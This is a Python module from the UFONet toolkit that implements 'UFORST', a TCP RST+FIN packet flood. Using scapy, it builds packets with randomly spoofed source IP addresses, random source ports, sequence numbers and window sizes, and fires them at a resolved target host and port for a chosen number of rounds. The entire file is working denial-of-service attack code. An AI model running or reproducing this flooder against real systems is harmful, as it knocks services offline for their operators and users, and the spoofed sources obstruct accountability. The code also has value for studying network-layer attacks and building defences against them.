#!/usr/bin/env python3 
# -*- coding: utf-8 -*-"
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core.mods._attack_common import AttackConfig, AttackError, resolve_target_ip
from core._target import target_host_port
import sys, random, socket
from urllib.parse import urlparse
try:
    from scapy.all import *
except ImportError:
    from core._ensure import ensure
    if ensure('scapy.all', 'scapy') is None:
        print("\nError importing: scapy lib.\n")
        sys.exit(2)
    from scapy.all import *

# UFONet TCP 'RST+FIN' packet attack (UFORST)
def randIP():
    ip = ".".join(map(str, (random.randint(0,255)for _ in range(4))))
    return ip

def randInt():
    x = random.randint(1,65535) # TCP ports
    return x

def rstize(ip, sport, rounds, cfg=None):
    cfg = cfg if cfg is not None else AttackConfig()
    n=0
    try:
        for x in range (0,int(rounds)):
            n=n+1
            s_zombie_port = randInt() 
            seq = randInt()
            window = randInt()
            IP_p = IP()
            IP_p.src = randIP()
            try:
                IP_p.dst = ip
            except Exception:
                print("[Error] [AI] [UFORST] Imposible to resolve IP from 'target' -> [Aborting!]\n")
                break
            TCP_l = TCP()
            TCP_l.sport = s_zombie_port
            TCP_l.dport = sport
            TCP_l.seq = seq
            TCP_l.window = window
            TCP_l.flags = "RF" # FLAGS SET (RST+FIN)
            try:
                send(IP_p/TCP_l, verbose=0)
                print("[Info] [AI] [UFORST] Firing 'crystalized stones' ["+str(n)+"] -> [CRYSTALIZING!]")
                cfg.pace(default=1.0)
            except Exception:
                print("[Error] [AI] [UFORST] Failed to engage with 'crystalized stones' ["+str(n)+"]")
    except Exception:
        print("[Error] [AI] [UFORST] Failing to engage... -> Is still target online? -> [Checking!]")

class UFORST(object):
    def attacking(self, target, rounds, config=None):
        cfg = config if config is not None else AttackConfig()
        print("[Info] [AI] TCP 'RST+FIN' (UFORST) is ready to fire: [" , rounds, "crystalized stones ]")
        target, sport = target_host_port(target)
        try:
            ip = resolve_target_ip(target, allow_private=cfg.allow_private)
        except AttackError as _gate:
            print("[Error] [AI] [UFORST] " + str(_gate))
            return
        rstize(ip, sport, rounds, cfg) # attack with UFORST using threading
